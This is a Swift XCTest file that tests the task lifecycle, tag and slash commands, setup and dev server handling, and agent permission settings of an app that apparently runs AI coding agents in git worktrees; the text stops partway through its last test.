import XCTest
@testable import ShiftCore

@MainActor
final class AppModelTests: XCTestCase {
    var git: MockGit!
    var agent: MockAgent!
    var servers: MockServers!
    var ports: MockPorts!
    var notifier: MockNotifier!
    var store: MockStore!
    var simulators: MockSimulators!
    var model: AppModel!
    var project: Project!
    var temp: URL!

    override func setUp() async throws {
        git = MockGit()
        agent = MockAgent()
        servers = MockServers()
        ports = MockPorts()
        notifier = MockNotifier()
        store = MockStore()
        simulators = MockSimulators()
        temp = FileManager.default.temporaryDirectory.appendingPathComponent("shift-tests-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: temp, withIntermediateDirectories: true)
        project = Project(name: "Spot", repoPath: temp.path, baseBranch: "main", serverCommand: "pnpm dev")
        store.state = AppState(projects: [project])
        model = makeModel()
        await model.start()
    }

    override func tearDown() async throws {
        try? FileManager.default.removeItem(at: temp)
    }

    func makeModel() -> AppModel {
        AppModel(services: Services(git: git, agents: [.claudeCode: agent], servers: servers, ports: ports,
                                    notifier: notifier, store: store, simulators: simulators),
                 worktrees: temp.appendingPathComponent("worktrees"))
    }

    func status(_ id: Int) -> TaskStatus? { model.task(id)?.status }

    func waitForStatus(_ id: Int, _ expected: TaskStatus, file: StaticString = #filePath, line: UInt = #line) async {
        await waitFor("task \(id) to become \(expected)", file: file, line: line) { self.status(id) == expected }
    }

    /// A task whose agent is parked mid-turn until the returned gate is opened.
    func createPausedTask(then outcome: AgentOutcome = .completed(summary: "Done")) async -> (Int, Gate) {
        let gate = Gate()
        agent.scripts.append([.emit(.sessionStarted(id: "s1")), .emit(.activity("Thinking…")),
                              .pause(gate), .emit(.finished(outcome))])
        let id = model.createTask(projectID: project.id, prompt: "Do the thing")!
        await waitFor("the agent to pause") { gate.waiting == 1 && self.model.task(id)?.activity == "Thinking…" }
        return (id, gate)
    }

    /// A finished task, with everything the first run produced already delivered.
    func createCompletedTask() async -> Int {
        let id = model.createTask(projectID: project.id, prompt: "Do the thing")!
        await waitForStatus(id, .completed)
        await model.flush()
        return id
    }

    /// State left behind by a previous launch.
    func relaunch(with task: TaskItem) async {
        store.state = AppState(projects: [project], tasks: [task], nextTaskID: task.id + 1)
        model = makeModel()
        await model.start()
        await model.flush()
    }

    func savedTask(_ id: Int, status: TaskStatus, worktreeExists: Bool = true, serverPID: Int32? = nil) -> TaskItem {
        TaskItem(id: id, projectID: project.id, title: "Old", status: status, agent: .claudeCode,
                 branch: "shift/\(id)", worktreePath: worktreeExists ? temp.path : temp.path + "/gone",
                 sessionID: "s9", port: id, serverPID: serverPID)
    }

    // MARK: Create

    func testAttachmentsGoToTheAgentAsPaths() async {
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .emit(.finished(.completed(summary: "Done")))]]
        let id = model.createTask(projectID: project.id, prompt: "", attachments: ["/tmp/shot.png"])!
        XCTAssertEqual(model.task(id)?.title, "shot.png")
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests[0].prompt, "Attached files:\n- /tmp/shot.png")
        XCTAssertEqual(Prompt(text: "Fix this", attachments: ["/a", "/b"]).agentText, "Fix this\n\nAttached files:\n- /a\n- /b")
    }

    func testTaskCommandStartsANewTask() async {
        XCTAssertEqual(AppModel.command("task", " /task  Fix the footer\n"), "Fix the footer")
        XCTAssertEqual(AppModel.command("task", "/task\nTwo\nlines"), "Two\nlines")
        XCTAssertNil(AppModel.command("task", "/tasks"))
        XCTAssertNil(AppModel.command("task", "Run /task later"))

        let id = await createCompletedTask()
        model.sendPrompt(taskID: id, text: "/task Fix the footer")
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Do the thing"])
        XCTAssertEqual(model.task(id + 1)?.prompts.map(\.text), ["Fix the footer"])
        XCTAssertEqual(model.task(id + 1)?.projectID, project.id)

        model.sendChat(projectID: project.id, text: "/task Fix the header")
        XCTAssertEqual(model.task(id + 2)?.prompts.map(\.text), ["Fix the header"])
    }

    func testTagCommandAddsTags() async {
        let id = await createCompletedTask()
        model.sendPrompt(taskID: id, text: "/tag foo, bar,,")
        model.sendPrompt(taskID: id, text: "/tag Bar, baz")
        XCTAssertEqual(model.task(id)?.tags, ["foo", "bar", "baz"])
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Do the thing"])
        let color = model.project(project.id)!.color(ofTag: "FOO")
        XCTAssertNotEqual(color, .gray)
        model.setTagColor(projectID: project.id, "Foo", .teal)
        XCTAssertEqual(model.project(project.id)?.color(ofTag: "foo"), .teal)
        model.sendPrompt(taskID: id, text: "/tag foo")
        XCTAssertEqual(model.project(project.id)?.color(ofTag: "foo"), .teal)
        model.removeTag(taskID: id, "bar")
        XCTAssertEqual(model.task(id)?.tags, ["foo", "baz"])
        XCTAssertEqual(model.project(project.id)?.tagNames, ["baz", "foo"], "no task has bar any more")
        // The tags popover keeps an unchecked tag listed until it closes.
        model.removeTag(taskID: id, "baz", keepUnused: true)
        XCTAssertEqual(model.project(project.id)?.tagNames, ["baz", "foo"])
        model.pruneTags(projectID: project.id)
        XCTAssertEqual(model.project(project.id)?.tagNames, ["foo"])
        model.sendPrompt(taskID: id, text: "/tag")
        XCTAssertNil(model.task(id)?.tags)
        XCTAssertEqual(model.project(project.id)?.tagNames, [])

        // Shared by two tasks: deleting takes it off both and out of the project.
        let other = await createCompletedTask()
        model.addTags(taskID: id, "shared")
        model.addTags(taskID: other, "Shared")
        XCTAssertTrue(model.tagIsShared(taskID: id, "SHARED"))
        model.deleteTag(projectID: project.id, "shared")
        XCTAssertNil(model.task(id)?.tags)
        XCTAssertNil(model.task(other)?.tags)
        XCTAssertEqual(model.project(project.id)?.tagNames, [])
        XCTAssertNil(AppModel.command("tag", "/tags x"))

        model.addTags(taskID: id, "ui, old")
        model.addTags(taskID: other, "Old")
        model.setTagColor(projectID: project.id, "old", .blue)
        model.renameTag(projectID: project.id, "old", to: "New")
        XCTAssertEqual(model.task(id)?.tags, ["ui", "New"])
        XCTAssertEqual(model.task(other)?.tags, ["New"])
        XCTAssertEqual(model.project(project.id)?.color(ofTag: "new"), .blue)
        model.renameTag(projectID: project.id, "new", to: "UI")
        XCTAssertEqual(model.task(id)?.tags, ["ui"], "merged into the existing tag")
        XCTAssertEqual(model.task(other)?.tags, ["ui"])
        XCTAssertEqual(model.project(project.id)?.tagNames, ["ui"])
    }

    func testCreateRunsToCompleted() async {
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .emit(.activity("Editing…")), .emit(.rawOutput("raw")),
                          .emit(.finished(.completed(summary: "Gap is 4px")))]]

        let id = model.createTask(projectID: project.id, prompt: "Set the gap to 4px. Thanks!")
        XCTAssertEqual(id, 3001)
        XCTAssertEqual(status(3001), .working)
        XCTAssertNotNil(model.task(3001)?.workingSince)

        await waitForStatus(3001, .completed)
        await model.flush()

        let task = model.task(3001)!
        XCTAssertEqual(task.title, "Set the gap to 4px")
        XCTAssertEqual(task.branch, "shift/3001")
        XCTAssertEqual(task.worktreePath, ShiftPaths.worktree(project: project, taskID: 3001,
                                                              root: temp.appendingPathComponent("worktrees")).path)
        XCTAssertEqual(task.port, 3001)
        XCTAssertNil(task.serverPID, "started when opened, or when the agent asks")
        XCTAssertEqual(task.sessionID, "s1")
        XCTAssertEqual(task.summary, "Gap is 4px")
        XCTAssertNil(task.activity)
        XCTAssertNil(task.workingSince)
        XCTAssertEqual(git.calls, ["create shift/3001 from main", "commit 3001"])
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertEqual(agent.requests.count, 1)
        XCTAssertNil(agent.requests[0].sessionID)
        XCTAssertEqual(agent.requests[0].prompt, "Set the gap to 4px. Thanks!")
        XCTAssertEqual(agent.requests[0].environment["PORT"], "3001")
        XCTAssertEqual(store.output(3001), "raw\n")
        XCTAssertEqual(notifier.notifications.map(\.body), ["Set the gap to 4px is ready for review."])
        XCTAssertEqual(notifier.notifications.map(\.taskID), [3001])
        XCTAssertEqual(notifier.notifications.map(\.title), [model.projects.first?.name])
        XCTAssertEqual(notifier.badges.last, 1)
        XCTAssertEqual(store.state.tasks, model.tasks)
        XCTAssertEqual(store.state.nextTaskID, 3002)
    }

    func testActivityIsShownWhileWorking() async {
        let (id, gate) = await createPausedTask()
        XCTAssertEqual(model.task(id)?.activity, "Thinking…")
        XCTAssertEqual(model.task(id)?.sessionID, "s1")
        XCTAssertEqual(status(id), .working)
        gate.open()
        await waitForStatus(id, .completed)
    }

    func testCompletedWithConflictingBaseBecomesConflict() async {
        git.canMerge = false
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .conflict)
        XCTAssertEqual(model.task(id)?.summary, "Done")
    }

    func testNeedsInputThenAnswerCompletes() async {
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .emit(.finished(.needsInput(question: "Which one?")))]]
        let id = model.createTask(projectID: project.id, prompt: "Add an empty state")!
        await waitForStatus(id, .needsInput)
        XCTAssertEqual(model.task(id)?.question, "Which one?")

        model.sendPrompt(taskID: id, text: "The first")
        XCTAssertEqual(status(id), .working)
        XCTAssertNil(model.task(id)?.question)

        await waitForStatus(id, .completed)
        await model.flush()
        XCTAssertEqual(agent.requests.count, 2)
        XCTAssertEqual(agent.requests[1].sessionID, "s1")
        XCTAssertEqual(agent.requests[1].prompt, "The first")
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Add an empty state", "The first"])
        XCTAssertEqual(notifier.notifications.map(\.body), ["Add an empty state needs your attention.", "Add an empty state is ready for review."])
        // Same worktree throughout, and no server: nothing asked for one.
        XCTAssertEqual(git.calls.filter { $0.hasPrefix("create") }.count, 1)
        XCTAssertTrue(servers.starts.isEmpty)
    }

    func testOptionsAreSetWithAQuestionAndClearedByTheAnswer() async {
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .emit(.finished(.needsInput(question: "Which language?", options: ["English", "Spanish"])))],
                         [.emit(.finished(.blocked(reason: "No network.", options: ["Retry"])))],
                         [.emit(.finished(.blocked(reason: "Still no network.")))]]
        let id = model.createTask(projectID: project.id, prompt: "Add a greeting")!
        await waitForStatus(id, .needsInput)
        XCTAssertEqual(model.task(id)?.options, ["English", "Spanish"])

        model.sendPrompt(taskID: id, text: "English")
        XCTAssertNil(model.task(id)?.options)
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.options, ["Retry"])

        // A block without options leaves none from before.
        model.sendPrompt(taskID: id, text: "Retry")
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Still no network.")
        XCTAssertNil(model.task(id)?.options)
    }

    func testOptionsAreClearedByMerge() async {
        agent.scripts = [[.emit(.finished(.blocked(reason: "Tests fail", options: ["Skip the failing test"])))]]
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.options, ["Skip the failing test"])
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .merged)
        XCTAssertNil(model.task(id)?.options)
    }

    func testAgentBlockedBecomesBlocked() async {
        agent.scripts = [[.emit(.finished(.blocked(reason: "No API key")))]]
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "No API key")
    }

    func testAgentStreamEndingWithoutOutcomeBecomesBlocked() async {
        agent.scripts = [[.emit(.activity("Starting…"))]]
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "The agent stopped unexpectedly.")
    }

    func testSetupFailureBlocksAndCanBeRetried() async {
        git.createError = MockError("base branch main not found")
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        await model.flush()

        XCTAssertEqual(model.task(id)?.blockedReason, "base branch main not found")
        XCTAssertTrue(agent.requests.isEmpty)
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertEqual(git.calls, [])
        XCTAssertEqual(store.state.tasks.first?.status, .blocked)

        git.createError = nil
        model.sendPrompt(taskID: id, text: "Try again")
        await waitForStatus(id, .completed)
        XCTAssertEqual(git.calls.first, "create shift/3001 from main")
        XCTAssertEqual(agent.requests.map(\.prompt), ["Do it\n\nTry again"])
    }

    // MARK: Setup command

    func useSetupCommand(_ command: String = "pnpm install") {
        project.setupCommand = command
        model.updateProject(project)
    }

    func testSetupCommandRunsInTheWorktreeBeforeServerAndAgent() async {
        useSetupCommand()
        let gate = Gate()
        servers.runGate = gate
        servers.runResult = CommandResult(exitCode: 0, output: "Done in 2s\n")
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the setup command to start") { gate.waiting == 1 }

        let task = model.task(id)!
        XCTAssertEqual(task.activity, "Setting up…")
        XCTAssertEqual(servers.runs, [.init(command: "pnpm install", directory: task.worktreePath, environment: [
            "SHIFT_REPO": temp.path, "SHIFT_WORKTREE": task.worktreePath, "PORT": "3001"])])
        XCTAssertEqual(git.calls, ["create shift/3001 from main"])
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertTrue(agent.requests.isEmpty)

        gate.open()
        await waitForStatus(id, .completed)
        XCTAssertEqual(store.output(id), "$ pnpm install\nDone in 2s\n")
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertEqual(agent.requests.count, 1)
        XCTAssertNil(model.task(id)?.activity)

        // Once per worktree, not once per prompt.
        model.sendPrompt(taskID: id, text: "More")
        await waitFor("the second run") { self.agent.requests.count == 2 && self.status(id) == .completed }
        XCTAssertEqual(servers.runs.count, 1)
    }

    func testNoSetupCommandRunsNothing() async {
        _ = await createCompletedTask()
        XCTAssertTrue(servers.runs.isEmpty)
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("exclude") })
    }

    func testSetupFilesAreExcludedAfterTheCommandAndBeforeTheAgent() async {
        useSetupCommand()
        let gate = Gate()
        servers.runGate = gate
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the setup command to start") { gate.waiting == 1 }
        XCTAssertEqual(git.calls, ["create shift/3001 from main"])

        gate.open()
        await waitForStatus(id, .completed)
        let worktree = model.task(id)!.worktreeURL.lastPathComponent
        XCTAssertEqual(Array(git.calls.prefix(3)),
                       ["create shift/3001 from main", "exclude \(worktree)", "commit \(worktree)"])
    }

    func testFailedSetupCommandExcludesNothing() async {
        useSetupCommand()
        servers.runResult = CommandResult(exitCode: 1, output: "boom\n")
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("exclude") })
    }

    func testFailingToExcludeSetupFilesBlocksBeforeTheAgentRuns() async {
        useSetupCommand()
        git.excludeError = GitError(message: "cannot write info/exclude")
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertTrue(agent.requests.isEmpty)
        XCTAssertFalse(git.calls.contains { $0.hasPrefix("commit") })
    }

    func testSetupCommandFailureBlocksWithTheEndOfItsOutput() async {
        useSetupCommand()
        servers.runResult = CommandResult(exitCode: 1, output: "one\ntwo\nthree\nfour\nfive\n\nzsh: command not found: pnpm\n")
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        await model.flush()

        XCTAssertEqual(model.task(id)?.blockedReason,
                       "Setup failed (exit code 1).\ntwo\nthree\nfour\nfive\nzsh: command not found: pnpm")
        XCTAssertNil(model.task(id)?.activity)
        XCTAssertTrue(agent.requests.isEmpty)
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertEqual(git.calls, ["create shift/3001 from main", "remove shift/3001"])
        XCTAssertEqual(notifier.notifications.last?.body, "Do it needs your attention.")

        // Fixed: the next prompt sets the task up again.
        servers.runResult = CommandResult(exitCode: 0)
        model.sendPrompt(taskID: id, text: "Try again")
        await waitForStatus(id, .completed)
        XCTAssertEqual(servers.runs.count, 2)
    }

    func testStopDuringSetupCommandCancelsItAndRollsBack() async {
        useSetupCommand()
        let gate = Gate()
        servers.runGate = gate
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the setup command to start") { gate.waiting == 1 }

        model.stop(taskID: id)
        await waitFor("the setup command to be cancelled") { gate.cancellations == 1 }
        XCTAssertEqual(model.task(id)?.blockedReason, "Stopped")
        XCTAssertNil(model.task(id)?.activity)

        servers.runResult = CommandResult(exitCode: 143)
        gate.open()
        await waitFor("the rollback") { self.git.calls.last == "remove shift/3001" }
        await model.flush()
        XCTAssertEqual(model.task(id)?.blockedReason, "Stopped")
        XCTAssertTrue(agent.requests.isEmpty)
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertTrue(notifier.notifications.isEmpty)
    }

    func testDeleteDuringSetupCommandCancelsIt() async {
        useSetupCommand()
        let gate = Gate()
        servers.runGate = gate
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the setup command to start") { gate.waiting == 1 }

        let deletion = Task { await self.model.delete(taskID: id) }
        await waitFor("the delete to cancel the setup command") { gate.cancellations == 1 }
        gate.open()
        await deletion.value

        XCTAssertNil(model.task(id))
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertNil(store.logs[id])
        XCTAssertTrue(agent.requests.isEmpty)
    }

    func testAddProjectSuggestsCommands() async throws {
        let repo = temp.appendingPathComponent("app")
        try FileManager.default.createDirectory(at: repo, withIntermediateDirectories: true)
        for (name, text) in [("pnpm-lock.yaml", ""), (".env", "A=1"), (".env.local", "B=2"),
                             ("package.json", #"{"scripts": {"dev": "vite"}}"#)] {
            try Data(text.utf8).write(to: repo.appendingPathComponent(name))
        }
        git.trackedPaths = [".env.local"]
        let added = await model.addProject(at: repo)
        XCTAssertEqual(added?.setupCommand, #"pnpm install && cp "$SHIFT_REPO/.env" ."#)
        XCTAssertEqual(added?.serverCommand, "pnpm run dev --port $PORT")
    }

    func testEmptyProjectTakesTheTypeItsCodeCallsFor() async throws {
        let repo = temp.appendingPathComponent("blank")
        try FileManager.default.createDirectory(at: repo, withIntermediateDirectories: true)
        let maybeAdded = await model.addProject(at: repo)
        let added = try XCTUnwrap(maybeAdded)
        XCTAssertEqual(added.type, .staticWebsite)
        XCTAssertNil(model.emptyBaseWarning(projectID: added.id))

        // A task holds the work while the base is still empty.
        model.createTask(projectID: added.id, prompt: "Make a Next.js app")
        XCTAssertNotNil(model.emptyBaseWarning(projectID: added.id))

        // The work reaches the base.
        for (name, text) in [("package-lock.json", "{}"), ("package.json", #"{"scripts": {"dev": "next dev"}}"#)] {
            try Data(text.utf8).write(to: repo.appendingPathComponent(name))
        }
        XCTAssertNil(model.emptyBaseWarning(projectID: added.id))
        await model.adoptDetectedType(added.id)
        let now = try XCTUnwrap(model.project(added.id))
        XCTAssertEqual(now.type, .dynamicWebsite)
        XCTAssertEqual(now.serverCommand, "npm run dev")
        XCTAssertEqual(now.setupCommand, "npm install")

        // Commands the user set are theirs: nothing is re-detected.
        var custom = now
        custom.type = .staticWebsite
        custom.serverCommand = "make serve"
        model.updateProject(custom)
        await model.adoptDetectedType(added.id)
        XCTAssertEqual(model.project(added.id)?.type, .staticWebsite)
    }

    func testEmptyNativeAppTakesTheBuildTargetItsCodeCallsFor() async throws {
        let repo = temp.appendingPathComponent("blank-app")
        try FileManager.default.createDirectory(at: repo, withIntermediateDirectories: true)
        let maybeAdded = await model.addProject(at: repo)
        var added = try XCTUnwrap(maybeAdded)
        added.type = .nativeApp
        model.updateProject(added)
        await model.adoptDetectedType(added.id)
        XCTAssertEqual(model.project(added.id)?.buildTargets, [], "nothing to build yet")

        // A merged task made the app, with a build script.
        XCTAssertTrue(FileManager.default.createFile(atPath: repo.appendingPathComponent("build.sh").path, contents: nil,
                                                    attributes: [.posixPermissions: 0o755]))
        await model.adoptDetectedType(added.id)
        let now = try XCTUnwrap(model.project(added.id))
        XCTAssertEqual(now.type, .nativeApp)
        XCTAssertEqual(now.buildTargets.map(\.command), ["./build.sh"])
    }

    func testTaskKeepsItsOwnModelAndPermissions() async {
        project.models[project.defaultAgent] = "opus"
        model.updateProject(project)
        let id = await createCompletedTask()
        XCTAssertEqual(model.task(id)?.model, "opus")
        XCTAssertEqual(model.task(id)?.permissions, .bypass)

        // The footer only sets what new tasks start with.
        project.permissions = .manual
        project.models[project.defaultAgent] = "haiku"
        model.updateProject(project)
        model.sendPrompt(taskID: id, text: "More")
        await waitFor("the second run") { self.agent.requests.count == 2 && self.status(id) == .completed }
        XCTAssertEqual(agent.requests.last?.permissions, .bypass)
        XCTAssertEqual(agent.requests.last?.model, "opus")

        // The task's own menus change its next prompt.
        model.setPermissions(taskID: id, to: .auto)
        model.setModel(taskID: id, to: "sonnet")
        model.sendPrompt(taskID: id, text: "Again")
        await waitFor("the third run") { self.agent.requests.count == 3 && self.status(id) == .completed }
        XCTAssertEqual(agent.requests.last?.permissions, .auto)
        XCTAssertEqual(agent.requests.last?.model, "sonnet")
        XCTAssertEqual(model.project(project.id)?.permissions, .manual, "The project's own are left as they are")
    }

    func testLastUsedModelCarriesToNewTasks() async {
        let id = await createCompletedTask()
        model.setModel(taskID: id, to: "sonnet")
        XCTAssertNil(model.project(project.id)?.models[project.defaultAgent], "A fixed preference stays as it is")

        project.usesLastModel = true
        model.updateProject(project)
        model.setModel(taskID: id, to: "fable")
        XCTAssertEqual(model.project(project.id)?.models[project.defaultAgent], "fable")
        let next = await createCompletedTask()
        XCTAssertEqual(model.task(next)?.model, "fable")
    }

    func testSavedTaskWithoutItsOwnPermissionsTakesTheProjects() async {
        project.permissions = .auto
        await relaunch(with: savedTask(2001, status: .completed))
        XCTAssertEqual(model.task(2001)?.permissions, .auto)
    }

    func testUninstalledAgentSwitchesToTheProjectDefault() async {
        agent.scripts = [[.emit(.sessionStarted(id: "s2")), .emit(.finished(.completed(summary: "Done")))]]
        git.existingBranches = ["shift/2001"]
        var saved = savedTask(2001, status: .needsInput)
        saved.agent = .codex
        saved.prompts = [Prompt(text: "First"), Prompt(text: "Second")]
        await relaunch(with: saved)

        model.sendPrompt(taskID: 2001, text: "Third")
        await waitForStatus(2001, .completed)
        XCTAssertEqual(model.task(2001)?.agent, .claudeCode)
        XCTAssertEqual(model.task(2001)?.sessionID, "s2")
        XCTAssertNil(agent.requests.first?.sessionID, "a Codex session does not carry over")
        XCTAssertEqual(agent.requests.first?.prompt, "First\n\nSecond\n\nThird")
    }

    func testNoInstalledAgentBlocks() async {
        agent.installation = nil
        model = makeModel()
        await model.start()
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Claude Code is not installed.")
        XCTAssertTrue(agent.requests.isEmpty)
    }

    func testServerFailureDoesNotFailTheTask() async {
        servers.startError = MockError("pnpm: command not found")
        servers.logs[3001] = "zsh: command not found: pnpm"
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .completed)
        await model.restartServer(taskID: id)
        XCTAssertEqual(model.task(id)?.status, .completed)
        XCTAssertNil(model.task(id)?.serverPID)
        XCTAssertEqual(store.output(id), "Dev server failed to start: pnpm: command not found\n")
        let running = await model.isServerRunning(taskID: id)
        XCTAssertFalse(running)
        let log = await model.serverLog(taskID: id)
        XCTAssertEqual(log, "zsh: command not found: pnpm\nDev server failed to start: pnpm: command not found")

        servers.startError = nil
        await model.restartServer(taskID: id)
        let restarted = await model.isServerRunning(taskID: id)
        XCTAssertTrue(restarted)
        let after = await model.serverLog(taskID: id)
        XCTAssertEqual(after, "zsh: command not found: pnpm")
    }

    func testServerThatDiesIsReportedNotRunning() async {
        let id = await createCompletedTask()
        await model.restartServer(taskID: id)
        let running = await model.isServerRunning(taskID: id)
        XCTAssertTrue(running)
        servers.crash(taskID: id)
        let dead = await model.isServerRunning(taskID: id)
        XCTAssertFalse(dead)
    }

    func testServerThatRunsButDoesNotAnswerIsReported() async {
        let id = await createCompletedTask()
        await model.restartServer(taskID: id)
        let answering = await model.isServerAnswering(taskID: id)
        XCTAssertTrue(answering)
        ports.silent = [model.task(id)!.port!]
        let silent = await model.isServerAnswering(taskID: id)
        XCTAssertFalse(silent)
        let running = await model.isServerRunning(taskID: id)
        XCTAssertTrue(running)
    }

    func testPortSkipsOnesHeldByOtherTasks() async {
        ports.taken = [3001]
        let first = await createCompletedTask()
        XCTAssertEqual(model.task(first)?.port, 3002)
        let second = model.createTask(projectID: project.id, prompt: "Another")!
        await waitForStatus(second, .completed)
        XCTAssertEqual(model.task(second)?.port, 3003)
    }

    func testIDsIncrementAndPersist() async {
        XCTAssertEqual(model.createTask(projectID: project.id, prompt: "One"), 3001)
        XCTAssertEqual(model.createTask(projectID: project.id, prompt: "Two"), 3002)
        await waitForStatus(3001, .completed)
        await waitForStatus(3002, .completed)
        await model.delete(taskID: 3002)
        await model.shutdown()
        XCTAssertEqual(store.state.nextTaskID, 3003)

        model = makeModel()
        await model.start()
        XCTAssertEqual(model.createTask(projectID: project.id, prompt: "Three"), 3003)
    }

    // MARK: Prompts

    func testPromptsSentWhileWorkingAreQueuedAndIntermediateOutcomeIsHidden() async {
        let (id, gate) = await createPausedTask(then: .needsInput(question: "Hidden?"))
        model.sendPrompt(taskID: id, text: "Also fix the header")
        model.sendPrompt(taskID: id, text: "And the footer")
        XCTAssertEqual(agent.requests.count, 1)
        XCTAssertEqual(status(id), .working)
        XCTAssertEqual(model.task(id)?.prompts.map(\.isPending), [false, true, true])

        var seen: Set<TaskStatus> = []
        let observer = observeStatuses(of: id) { seen.insert($0) }
        gate.open()
        await waitForStatus(id, .completed)
        await model.flush()
        observer.cancel()

        XCTAssertEqual(seen, [.completed])
        XCTAssertEqual(agent.requests.count, 2)
        XCTAssertEqual(agent.requests[1].prompt, "Also fix the header\n\nAnd the footer")
        XCTAssertEqual(agent.requests[1].sessionID, "s1")
        XCTAssertNil(model.task(id)?.question)
        XCTAssertEqual(model.task(id)?.prompts.map(\.isPending), [false, false, false])
        XCTAssertEqual(notifier.notifications.map(\.body), ["Do the thing is ready for review."])
    }

    func testPromptSentWhileWorkingGoesIntoTheRunningSession() async {
        agent.takesFollowUps = true
        let (id, gate) = await createPausedTask()
        model.sendPrompt(taskID: id, text: "Also create b.txt")
        XCTAssertEqual(agent.followUps, ["Also create b.txt"])
        XCTAssertEqual(model.task(id)?.prompts.map(\.isPending), [false, false])
        XCTAssertEqual(status(id), .working)

        gate.open()
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests.count, 1, "no second turn: the agent already had it")
    }

    func testRunMarkersNameTheDeliveredPrompts() async {
        agent.takesFollowUps = true
        let (id, gate) = await createPausedTask()
        model.sendPrompt(taskID: id, text: "Also create b.txt")
        gate.open()
        await waitForStatus(id, .completed)
        await model.flush()
        let prompts = model.task(id)?.prompts.map(\.id) ?? []
        await waitFor("both markers") { self.store.markedPrompts(id).count == 2 }
        XCTAssertEqual(store.markedPrompts(id), [[prompts[0]], [prompts[1]]])

        // A new run of the same task.
        model.sendPrompt(taskID: id, text: "One more")
        await waitForStatus(id, .completed)
        XCTAssertEqual(store.markedPrompts(id).last, model.task(id)?.prompts.last.map { [$0.id] })
    }

    func testPromptsThatWaitedForTheNextTurnAreMarkedThere() async {
        let gate = Gate()
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .pause(gate), .emit(.finished(.completed(summary: "A")))]]
        guard let id = model.createTask(projectID: project.id, prompt: "First") else { return XCTFail("No task") }
        await waitFor("agent running") { gate.waiting == 1 }
        model.sendPrompt(taskID: id, text: "Second")
        model.sendPrompt(taskID: id, text: "Third")
        gate.open()
        await waitForStatus(id, .completed)
        let prompts = model.task(id)?.prompts.map(\.id) ?? []
        XCTAssertEqual(store.markedPrompts(id), [[prompts[0]], [prompts[1], prompts[2]]])
    }

    func testResumeMarkerCarriesShiftsOwnWords() async throws {
        let gate = Gate()
        agent.scripts = [[.pause(gate)]]
        guard let id = model.createTask(projectID: project.id, prompt: "First") else { return XCTFail("No task") }
        await waitFor("agent running") { gate.waiting == 1 }
        model.stop(taskID: id)
        gate.open()
        await waitFor("stopped") { self.model.task(id)?.status == .blocked }
        model.resume(taskID: id)
        await waitForStatus(id, .completed)
        var parser = TranscriptParser(agent: .claudeCode)
        _ = parser.feed(Data((store.logs[id] ?? "").utf8))
        XCTAssertEqual(parser.turns.last?.text, AppModel.continuePrompt)
    }

    func testTranscriptReaderReadsTheTasksLog() async {
        agent.scripts = [[.emit(.rawOutput(#"{"type":"assistant","message":{"content":[{"type":"text","text":"Hi."}]},"parent_tool_use_id":null}"#)),
                          .emit(.finished(.completed(summary: "Hi.")))]]
        guard let id = model.createTask(projectID: project.id, prompt: "First") else { return XCTFail("No task") }
        await waitForStatus(id, .completed)
        let turns = await model.transcript(taskID: id)?.update()
        XCTAssertEqual(turns?.map(\.blocks), [[.message("Hi.")]])
        XCTAssertEqual(turns?.first?.promptIDs, model.task(id)?.prompts.map(\.id))
    }

    func testPendingPromptIsDeliveredOnceTheAgentCanTakeIt() async {
        let first = Gate(), second = Gate()
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .pause(first), .listen, .emit(.activity("Editing…")),
                          .pause(second), .emit(.finished(.completed(summary: "Done")))]]
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitFor("the agent to pause") { first.waiting == 1 }
        model.sendPrompt(taskID: id, text: "Also b.txt")
        XCTAssertEqual(model.task(id)?.prompts.last?.isPending, true)

        first.open()
        await waitFor("the follow-up to be delivered") { self.model.task(id)?.prompts.last?.isPending == false }
        XCTAssertEqual(agent.followUps, ["Also b.txt"])
        second.open()
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests.count, 1)
    }

    func testPendingPromptPersistsAsPendingAndIsDroppedOnRelaunch() async {
        let (id, _) = await createPausedTask()
